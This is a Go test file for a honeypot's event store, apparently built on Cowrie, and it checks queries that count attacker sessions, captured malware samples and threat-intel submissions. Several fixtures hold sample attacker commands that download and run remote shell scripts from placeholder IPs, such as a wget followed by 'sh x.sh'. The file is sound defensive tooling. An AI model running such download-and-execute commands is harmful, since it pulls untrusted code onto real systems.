package store

import (
	"context"
	"database/sql"
	"fmt"
	"testing"
	"time"

	"github.com/networkshard/shardlure/pkg/models"
)

const (
	funnelNetworkRaw  = `{"eventid":"cowrie.session.file_download","url":"https://files.invalid/sample","destfile":"/tmp/sample"}`
	funnelFailedRaw   = `{"eventid":"cowrie.session.file_download.failed","url":"http://files.invalid/missing"}`
	funnelRedirectRaw = `{"eventid":"cowrie.session.file_download","message":"Saved redir contents with SHA-256: abcd","destfile":"/tmp/output"}`
	funnelStdinRaw    = `{"eventid":"cowrie.session.file_download","message":"Saved stdin contents with SHA-256: abcd","destfile":""}`
)

func funnelFileActivity(t *testing.T, s *Store, ts time.Time, session, raw string) int64 {
	t.Helper()
	e := &models.Event{TS: ts, Source: models.SourceCowrie, Kind: models.KindFileDown, SessionID: session, Raw: raw}
	if err := s.InsertEvent(e); err != nil {
		t.Fatal(err)
	}
	return e.ID
}

func funnelEventFrom(t *testing.T, s *Store, ts time.Time, source models.Source, kind models.EventKind, session, command string) int64 {
	t.Helper()
	e := &models.Event{TS: ts, Source: source, Kind: kind, SrcIP: "203.0.113.9", SessionID: session, Command: command}
	switch kind {
	case models.KindFileDown:
		e.Raw = funnelNetworkRaw
	case models.KindFileUp:
		e.Raw = `{"eventid":"cowrie.session.file_upload","filename":"sample","url":"/tmp/sample"}`
	}
	if err := s.InsertEvent(e); err != nil {
		t.Fatal(err)
	}
	return e.ID
}

func funnelEvent(t *testing.T, s *Store, ts time.Time, kind models.EventKind, session, command string) {
	t.Helper()
	funnelEventFrom(t, s, ts, models.SourceCowrie, kind, session, command)
}

func funnelArtifact(t *testing.T, s *Store, url, sha, origin string, size int64, first, fetched time.Time) {
	t.Helper()
	if err := s.RecordArtifact(Artifact{TS: fetched, CreatedAt: first, FirstObservedAt: first, LastSuccessfulFetchAt: fetched, URL: url, SHA256: sha, SizeBytes: size, Origin: origin, Status: "fetched"}); err != nil {
		t.Fatal(err)
	}
}

func funnelPolicy() SharePolicy {
	return SharePolicy{MinBytes: 64, Origins: []string{"cowrie_download", "cowrie_file_download", "quarantine_fetch"}}
}

// Every fixture row below exists to make one plausible wrong query fail: a
// per-event count, a missing Cowrie/session filter, a per-row artifact count, a
// per-row "new" judgement, or a dropped legacy branch.
func TestPayloadFunnelCountsEachStage(t *testing.T) {
	s := newTestStore(t, "funnel.db")
	now := time.Now().UTC()
	since := now.Add(-24 * time.Hour)
	in := now.Add(-time.Hour)
	old := now.Add(-48 * time.Hour)
	month := now.Add(-30 * 24 * time.Hour)

	// s1: connect, login, two download commands. s2: connect only (twice).
	// s3: connect, login, recon. s4: an upload with no command.
	// Repeated kinds per session pin COUNT(DISTINCT session_id), not events.
	funnelEvent(t, s, in, models.KindConnect, "s1", "")
	funnelEvent(t, s, in, models.KindAccepted, "s1", "")
	funnelEvent(t, s, in, models.KindCommand, "s1", "cd /tmp; wget http://198.51.100.7/x.sh; sh x.sh")
	funnelEvent(t, s, in, models.KindCommand, "s1", "curl -O http://198.51.100.7/y.sh")
	funnelEvent(t, s, in, models.KindConnect, "s2", "")
	funnelEvent(t, s, in, models.KindConnect, "s2", "")
	funnelEvent(t, s, in, models.KindConnect, "s3", "")
	funnelEvent(t, s, in, models.KindAccepted, "s3", "")
	funnelEvent(t, s, in, models.KindCommand, "s3", "uname -a")
	funnelEvent(t, s, in, models.KindFileUp, "s4", "")
	// s5: a pre-v20 legacy row (ts_unix_ns NULL, offset timestamp) inside the
	// window; dropping the legacy branch loses it.
	legacy := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindConnect, "s5", "")
	if _, err := s.db.Exec("UPDATE events SET ts=?,ts_unix_ns=NULL WHERE id=?", in.In(time.FixedZone("", -5*3600)).Format(time.RFC3339), legacy); err != nil {
		t.Fatal(err)
	}
	// Journal rows (a real-sshd login) and session-less Cowrie rows are not
	// funnel sessions.
	funnelEventFrom(t, s, in, models.SourceJournal, models.KindAccepted, "j1", "")
	funnelEventFrom(t, s, in, models.SourceJournal, models.KindConnect, "j1", "")
	funnelEvent(t, s, in, models.KindConnect, "", "")
	funnelEvent(t, s, in, models.KindCommand, "", "wget http://198.51.100.9/z")
	// Outside the window: must not count.
	funnelEvent(t, s, old, models.KindConnect, "s9", "")
	funnelEvent(t, s, old, models.KindCommand, "s9", "curl https://198.51.100.8/y")

	pol := funnelPolicy()
	// aaaa: new + captured, recorded twice (two URLs) — counts once.
	funnelArtifact(t, s, "http://198.51.100.7/x.sh", "aaaa", "quarantine_fetch", 900, in, in)
	funnelArtifact(t, s, "http://198.51.100.7/x2.sh", "aaaa", "quarantine_fetch", 900, in, in)
	// bbbb: captured, not new. The in-window row claims a first observation
	// of `in`, but an older row of the same hash was first seen a month ago:
	// "new" is per hash (earliest observation), not per row.
	funnelArtifact(t, s, "cowrie-download:bbbb", "bbbb", "cowrie_download", 4096, in, in)
	funnelArtifact(t, s, "cowrie-download:bbbb-old", "bbbb", "cowrie_download", 4096, month, month)
	funnelArtifact(t, s, "cowrie-tty:cccc", "cccc", "cowrie_tty", 9000, in, in)         // tty: excluded
	funnelArtifact(t, s, "cowrie-download:dddd", "dddd", "cowrie_download", 10, in, in) // < 64 B: excluded

	if err := s.RecordBazaarUpload(BazaarUpload{SHA256: "aaaa", UploadedAt: in, ResponseStatus: "inserted"}); err != nil {
		t.Fatal(err)
	}
	if err := s.RecordBazaarUpload(BazaarUpload{SHA256: "bbbb", UploadedAt: in, ResponseStatus: "file_already_known"}); err != nil {
		t.Fatal(err)
	}
	if err := s.RecordURLhausSubmission("http://198.51.100.7/x.sh", "ok", in); err != nil {
		t.Fatal(err)
	}
	// A pre-v22 ledger row (no exact key yet) is read through the legacy branch.
	if err := s.RecordURLhausSubmission("http://198.51.100.7/y.sh", "ok", in); err != nil {
		t.Fatal(err)
	}
	if _, err := s.db.Exec("UPDATE urlhaus_submissions SET submitted_at_key=NULL WHERE url=?", "http://198.51.100.7/y.sh"); err != nil {
		t.Fatal(err)
	}
	// A URL URLhaus already listed (recorded by Share's duplicate pre-check)
	// is not a submission of ours; only the two "ok" rows count as shared.
	if err := s.RecordURLhausSubmission("http://198.51.100.7/listed-elsewhere", URLhausStatusAlreadyListed, in); err != nil {
		t.Fatal(err)
	}
	// An older build recorded the plaintext already_queued answer under its
	// own status; a pre-v22 row (no exact key) exercises the legacy branch of
	// the filtered count too.
	if err := s.RecordURLhausSubmission("http://198.51.100.7/queued-elsewhere", URLhausStatusAlreadyQueued, in); err != nil {
		t.Fatal(err)
	}
	if _, err := s.db.Exec("UPDATE urlhaus_submissions SET submitted_at_key=NULL WHERE url=?", "http://198.51.100.7/queued-elsewhere"); err != nil {
		t.Fatal(err)
	}
	if err := s.RecordThreatFoxSubmission("198.51.100.7:80", "ip:port", "elf.mirai", "ok", old); err != nil {
		t.Fatal(err)
	}
	if err := s.RecordThreatFoxSubmission("198.51.100.7:443", "ip:port", "elf.mirai", "submitted", in); err != nil {
		t.Fatal(err)
	}
	if err := s.RecordThreatFoxSubmission("198.51.100.7:8080", "ip:port", "elf.mirai", "duplicate", in); err != nil {
		t.Fatal(err)
	}

	got, err := s.PayloadFunnel(context.Background(), since, pol)
	if err != nil {
		t.Fatal(err)
	}
	// s4 is an upload event with no capture job: the event count and the
	// untracked (pending) classification are telemetry, separate from stages.
	want := FunnelCounts{Connected: 4, LoggedIn: 2, RanCommands: 2, DownloadAttempt: 2, TransferSignals: 2, Captured: 2, NewPayloads: 1, SharedBazaar: 1, SharedURLhaus: 2, SharedThreatFox: 1,
		UploadEvents: 1, UploadPending: 1, TTYRecordings: 1}
	if got != want {
		t.Fatalf("funnel = %+v, want %+v", got, want)
	}
}

// RecordArtifactObservation writes status=fetched with no fetch time. Such a
// row is not captured (the share path cannot see it), so it must not surface
// as new either: NewPayloads is a subset of Captured.
func TestPayloadFunnelNewIsSubsetOfCaptured(t *testing.T) {
	s := newTestStore(t, "funnel-subset.db")
	now := time.Now().UTC()
	if err := s.RecordArtifactObservation(Artifact{TS: now, FirstObservedAt: now, URL: "cowrie-download:ffff", SHA256: "ffff", SizeBytes: 4096, Origin: "cowrie_download", Status: "fetched"}); err != nil {
		t.Fatal(err)
	}
	got, err := s.PayloadFunnel(context.Background(), now.Add(-time.Hour), funnelPolicy())
	if err != nil {
		t.Fatal(err)
	}
	if got.NewPayloads > got.Captured || got.Captured != 0 {
		t.Fatalf("observation-only row: want Captured=0 and NewPayloads<=Captured, got %+v", got)
	}
}

// A hash first observed under a non-shareable origin is not new when a
// shareable fetch of the same bytes arrives later.
func TestPayloadFunnelNewJudgesEveryRowOfTheHash(t *testing.T) {
	s := newTestStore(t, "funnel-anyorigin.db")
	now := time.Now().UTC()
	in := now.Add(-time.Hour)
	funnelArtifact(t, s, "cowrie-tty:gggg", "gggg", "cowrie_tty", 4096, now.Add(-72*time.Hour), now.Add(-72*time.Hour))
	funnelArtifact(t, s, "http://198.51.100.7/g", "gggg", "quarantine_fetch", 4096, in, in)
	got, err := s.PayloadFunnel(context.Background(), now.Add(-24*time.Hour), funnelPolicy())
	if err != nil {
		t.Fatal(err)
	}
	if got.Captured != 1 || got.NewPayloads != 0 {
		t.Fatalf("want Captured=1 NewPayloads=0, got %+v", got)
	}
}

func TestPayloadFunnelZeroPolicyCapturesNothing(t *testing.T) {
	s := newTestStore(t, "funnel-zero.db")
	now := time.Now().UTC()
	funnelArtifact(t, s, "cowrie-download:eeee", "eeee", "cowrie_download", 4096, now, now)
	got, err := s.PayloadFunnel(context.Background(), now.Add(-time.Hour), SharePolicy{})
	if err != nil {
		t.Fatal(err)
	}
	if got.Captured != 0 || got.NewPayloads != 0 {
		t.Fatalf("a zero SharePolicy must select nothing (fail closed), got %+v", got)
	}
}

func TestPayloadFunnelHonoursCancellation(t *testing.T) {
	s := newTestStore(t, "funnel-cancel.db")
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := s.PayloadFunnel(ctx, time.Now().Add(-time.Hour), SharePolicy{MinBytes: 64, Origins: []string{"quarantine_fetch"}}); err == nil {
		t.Fatal("a cancelled context must abort the funnel query")
	}
}

// funnelFileJob inserts a capture job for an event. The tests below exercise
// classification only; no worker runs in them.
func funnelFileJob(t *testing.T, s *Store, eventID int64, state, resultSHA string) {
	t.Helper()
	now := captureTime(time.Now().UTC())
	if _, err := s.db.Exec(`INSERT INTO capture_file_jobs(event_id,state,result_sha256,next_attempt_at,created_at,updated_at)
VALUES(?,?,?,?,?,?)`, eventID, state, resultSHA, now, now, now); err != nil {
		t.Fatal(err)
	}
}

// TestTransferTelemetryCountsDirectionsAndOutcomes pins the direction split
// and the three archive-outcome buckets. Every file event is classified exactly
// once, including events with no capture job (untracked counts as pending) and
// events outside the window or from the journal, which must not count at all.
func TestTransferTelemetryCountsDirectionsAndOutcomes(t *testing.T) {
	s := newTestStore(t, "funnel-transfer.db")
	if err := s.ensureFileCaptureTable(); err != nil {
		t.Fatal(err)
	}
	now := time.Now().UTC()
	since := now.Add(-24 * time.Hour)
	in := now.Add(-time.Hour)
	old := now.Add(-48 * time.Hour)

	uploadArch1 := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u1", "")
	uploadArch2 := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u2", "")
	uploadPending := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u3", "")
	funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "", "") // untracked, without a session
	uploadRejected := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u5", "")
	uploadFailed := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u6", "")
	uploadEmptyHash := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u7", "")

	downloadArch := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d1", "")
	downloadPending := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d2", "")
	downloadUntracked := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d3", "")
	downloadFailed := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d4", "")

	outside := funnelEventFrom(t, s, old, models.SourceCowrie, models.KindFileUp, "u-old", "")
	journal := funnelEventFrom(t, s, in, models.SourceJournal, models.KindFileDown, "j1", "")

	funnelFileJob(t, s, uploadArch1, "archived", "aaaa")
	funnelFileJob(t, s, uploadArch2, "archived", "aaaa")
	funnelFileJob(t, s, uploadPending, "retry", "")
	funnelFileJob(t, s, uploadRejected, "rejected", "")
	funnelFileJob(t, s, uploadFailed, "failed", "")
	funnelFileJob(t, s, uploadEmptyHash, "archived", "")
	funnelFileJob(t, s, downloadArch, "archived", "bbbb")
	funnelFileJob(t, s, downloadPending, "pending", "")
	funnelFileJob(t, s, downloadFailed, "failed", "")
	funnelFileJob(t, s, outside, "archived", "cccc")
	funnelFileJob(t, s, journal, "archived", "dddd")
	// The upload without a session is still an event, not an extra session.
	_ = downloadUntracked // no job: counts as pending/untracked

	// Session activity is independent of the transfer split; a tunnel and
	// failed logins must not inflate accepted/command counts.
	funnelEvent(t, s, in, models.KindFailedPass, "a1", "")
	funnelEvent(t, s, in, models.KindInvalidUser, "a2", "")
	funnelEvent(t, s, in, models.KindTunnel, "t1", "")

	got, err := s.PayloadFunnel(context.Background(), since, funnelPolicy())
	if err != nil {
		t.Fatal(err)
	}
	want := FunnelCounts{
		AuthFailed: 2, Tunnel: 1, DownloadAttempt: 10, TransferSignals: 10,
		UploadEvents: 7, DownloadEvents: 4,
		UploadArchived: 3, UploadPending: 2, UploadRejected: 2,
		DownloadArchived: 1, DownloadPending: 2, DownloadRejected: 1,
		UploadHashes: 1, DownloadHashes: 1,
	}
	if got != want {
		t.Fatalf("telemetry = %+v, want %+v", got, want)
	}
	for _, dir := range []struct {
		events, archived, pending, rejected int64
		name                                string
	}{
		{got.UploadEvents, got.UploadArchived, got.UploadPending, got.UploadRejected, "upload"},
		{got.DownloadEvents, got.DownloadArchived, got.DownloadPending, got.DownloadRejected, "download"},
	} {
		if dir.events != dir.archived+dir.pending+dir.rejected {
			t.Fatalf("%s events = %d, want archived+pending+rejected = %d (%+v)", dir.name, dir.events, dir.archived+dir.pending+dir.rejected, got)
		}
	}
}

func TestPayloadFunnelSeparatesFileActivity(t *testing.T) {
	s := newTestStore(t, "funnel-activity.db")
	since := time.Date(2026, 11, 1, 8, 0, 0, 0, time.UTC)
	before := since.Add(-time.Nanosecond)
	// Simultaneous network records in one session are two events but one
	// signal. A session-less network record does not add another signal.
	funnelFileActivity(t, s, since, "network", funnelFailedRaw)
	funnelFileActivity(t, s, since, "network", `{"eventid":"cowrie.session.file_download","url":"tftp://192.0.2.7/x"}`)
	funnelFileActivity(t, s, since, "", `{"eventid":"cowrie.session.file_download","url":"HTTPS://[2001:db8::1]/x"}`)
	funnelFileActivity(t, s, since, "failed-only", `{"eventid":"cowrie.session.file_download.failed"}`)
	funnelFileActivity(t, s, before, "old", funnelNetworkRaw)
	funnelFileActivity(t, s, since, "redirect", funnelRedirectRaw)
	funnelFileActivity(t, s, since, "stdin", funnelStdinRaw)
	funnelFileActivity(t, s, since, "redirect", `{"eventid":"cowrie.session.file_download","message":"Saved redir contents with SHA-256: abcd","url":"http://files.invalid/local","destfile":"http://files.invalid/local"}`)
	funnelEventFrom(t, s, since, models.SourceJournal, models.KindFileDown, "journal", "")
	// A command field that looks like a URL isn't proof of a download.
	unknown := []string{
		"", `{"eventid":"cowrie.session.file_download","url":"http://files.invalid/`,
		`{"eventid":"cowrie.session.file_download"}`,
		`{"eventid":"cowrie.session.file_download","destfile":"/tmp/no-proof"}`,
		`{"eventid":"cowrie.session.file_download","url":"/tmp/local"}`,
		`{"eventid":"cowrie.session.file_download","url":"file:///tmp/local"}`,
		`{"eventid":"cowrie.session.file_download","url":"https://"}`,
		`{"eventid":"cowrie.session.file_download","url":["https://files.invalid/a"]}`,
		`{"eventid":"cowrie.command.input","url":"https://files.invalid/a"}`,
		`{"eventid":"cowrie.session.file_download","message":"Saved stdin contents with SHA-256: abcd","destfile":"/tmp/conflict"}`,
	}
	for _, raw := range unknown {
		e := &models.Event{TS: since, Source: models.SourceCowrie, Kind: models.KindFileDown, SessionID: "unknown", Command: "http://files.invalid/a", Raw: raw}
		if err := s.InsertEvent(e); err != nil {
			t.Fatal(err)
		}
	}
	// TTY recording counts are artifacts (not unique hashes), have no
	// successful-fetch clock and must not enter the payload stages.
	for i, item := range []struct {
		when   time.Time
		status string
	}{{before, "fetched"}, {since, "fetched"}, {since, "fetched"}, {since, "empty"}} {
		if _, err := s.execWrite(`INSERT INTO artifacts(url,created_at,ts,sha256,origin,status)
VALUES(?,?,?,'abcd','cowrie_tty',?)`, fmt.Sprintf("cowrie-tty:%d", i), captureTime(item.when), captureTime(since), item.status); err != nil {
			t.Fatal(err)
		}
	}
	got, err := s.PayloadFunnel(t.Context(), since, funnelPolicy())
	if err != nil {
		t.Fatal(err)
	}
	want := FunnelCounts{
		DownloadAttempt: 5, TransferSignals: 2, DownloadEvents: 4, FailedDownloads: 2, DownloadPending: 4,
		RedirectEvents: 2, StdinEvents: 1, UnknownFileEvents: int64(len(unknown)), TTYRecordings: 2,
	}
	if got != want {
		t.Fatalf("funnel activity = %+v, want %+v", got, want)
	}
}

// TestTransferTelemetryPayloadDirections pins that an artifact hash's direction
// comes from archived capture jobs linked to Cowrie events, not from the
// artifact's origin or URL. Pending-only, out-of-window, journal and unhashed
// jobs must stay unknown.
func TestTransferTelemetryPayloadDirections(t *testing.T) {
	s := newTestStore(t, "funnel-directions.db")
	if err := s.ensureFileCaptureTable(); err != nil {
		t.Fatal(err)
	}
	now := time.Now().UTC()
	since := now.Add(-24 * time.Hour)
	in := now.Add(-time.Hour)
	old := now.Add(-48 * time.Hour)

	up1 := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u1", "")
	up2 := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u2", "")
	down := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d1", "")
	upOnly := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u3", "")
	downOnly := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileDown, "d2", "")
	pending := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "p1", "")
	outside := funnelEventFrom(t, s, old, models.SourceCowrie, models.KindFileDown, "d-old", "")
	journal := funnelEventFrom(t, s, in, models.SourceJournal, models.KindFileUp, "j1", "")
	empty := funnelEventFrom(t, s, in, models.SourceCowrie, models.KindFileUp, "u4", "")

	// aaaa was both uploaded twice and downloaded once: direction "both".
	funnelFileJob(t, s, up1, "archived", "aaaa")
	funnelFileJob(t, s, up2, "archived", "aaaa")
	funnelFileJob(t, s, down, "archived", "aaaa")
	funnelFileJob(t, s, upOnly, "archived", "eeee")
	funnelFileJob(t, s, downOnly, "archived", "bbbb")
	funnelFileJob(t, s, pending, "pending", "cccc")
	funnelFileJob(t, s, outside, "archived", "dddd")
	funnelFileJob(t, s, journal, "archived", "ffff")
	funnelFileJob(t, s, empty, "archived", "")
	// Overlapping event times and identical session IDs must not lend
	// activity across hashes. A failed network attempt proves no bytes.
	for _, item := range []struct{ hash, raw string }{
		{"redir", funnelRedirectRaw}, {"stdin", funnelStdinRaw},
		{"local", funnelRedirectRaw}, {"local", funnelStdinRaw},
		{"mixed", funnelNetworkRaw}, {"mixed", funnelRedirectRaw},
		{"failed", funnelFailedRaw}, {"unknown", `{"eventid":`},
		{"eeee", funnelFailedRaw},
	} {
		id := funnelFileActivity(t, s, in, "same", item.raw)
		funnelFileJob(t, s, id, "archived", item.hash)
	}

	got, err := s.PayloadTransferDirections(context.Background(), since,
		[]string{"aaaa", "bbbb", "cccc", "dddd", "eeee", "ffff", "", "aaaa", "redir", "stdin", "local", "mixed", "failed", "unknown"})
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]PayloadTransferDirection{
		"aaaa":  {Uploads: 2, Downloads: 1},
		"bbbb":  {Downloads: 1},
		"eeee":  {Uploads: 1},
		"redir": {Redirects: 1},
		"stdin": {Stdin: 1},
		"local": {Redirects: 1, Stdin: 1},
		"mixed": {Downloads: 1, Redirects: 1},
	}
	if len(got) != len(want) {
		t.Fatalf("directions = %+v, want %+v", got, want)
	}
	for sha, d := range want {
		if got[sha] != d {
			t.Fatalf("%s = %+v, want %+v (all: %+v)", sha, got[sha], d, got)
		}
	}
	for sha, label := range map[string]string{
		"aaaa": "both", "bbbb": "download", "eeee": "upload",
		"redir": "redirect", "stdin": "stdin", "local": "mixed", "mixed": "mixed",
	} {
		if l := got[sha].Label(); l != label {
			t.Fatalf("%s label = %q, want %q", sha, l, label)
		}
	}
	for _, unknown := range []string{"cccc", "dddd", "ffff", "0000", "failed", "unknown"} {
		if _, ok := got[unknown]; ok {
			t.Fatalf("%s must stay unknown: %+v", unknown, got)
		}
		if l := got[unknown].Label(); l != "" {
			t.Fatalf("missing %s label = %q, want empty", unknown, l)
		}
	}
}

func TestTransferTelemetryDirectionsMaximumLibraryPage(t *testing.T) {
	s := newTestStore(t, "funnel-directions-page.db")
	if err := s.ensureFileCaptureTable(); err != nil {
		t.Fatal(err)
	}
	const n = 1000
	now := time.Now().UTC()
	hashes := make([]string, n)
	if err := s.WithTx(func(tx *sql.Tx) error {
		for i := 0; i < n; i++ {
			e := &models.Event{TS: now.Add(-time.Hour), Source: models.SourceCowrie, Kind: models.KindFileUp, SrcIP: "203.0.113.9", SessionID: "batch"}
			if err := insertEvent(tx, e); err != nil {
				return err
			}
			sha := fmt.Sprintf("%064x", i)
			hashes[i] = sha
			stamp := captureTime(now)
			if _, err := tx.Exec(`INSERT INTO capture_file_jobs(event_id,state,result_sha256,next_attempt_at,created_at,updated_at)
VALUES(?, 'archived', ?, ?, ?, ?)`, e.ID, sha, stamp, stamp, stamp); err != nil {
				return err
			}
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	got, err := s.PayloadTransferDirections(context.Background(), now.Add(-24*time.Hour), hashes)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != n {
		t.Fatalf("directions = %d, want %d", len(got), n)
	}
	for _, sha := range hashes {
		if d := got[sha]; d.Uploads != 1 || d.Downloads != 0 {
			t.Fatalf("%s = %+v, want one upload", sha, d)
		}
	}
}

func TestTransferTelemetryDirectionsCancellation(t *testing.T) {
	s := newTestStore(t, "funnel-directions-cancel.db")
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := s.PayloadTransferDirections(ctx, time.Now().Add(-time.Hour), []string{"aaaa"}); err == nil {
		t.Fatal("a cancelled context must abort the direction query")
	}
}
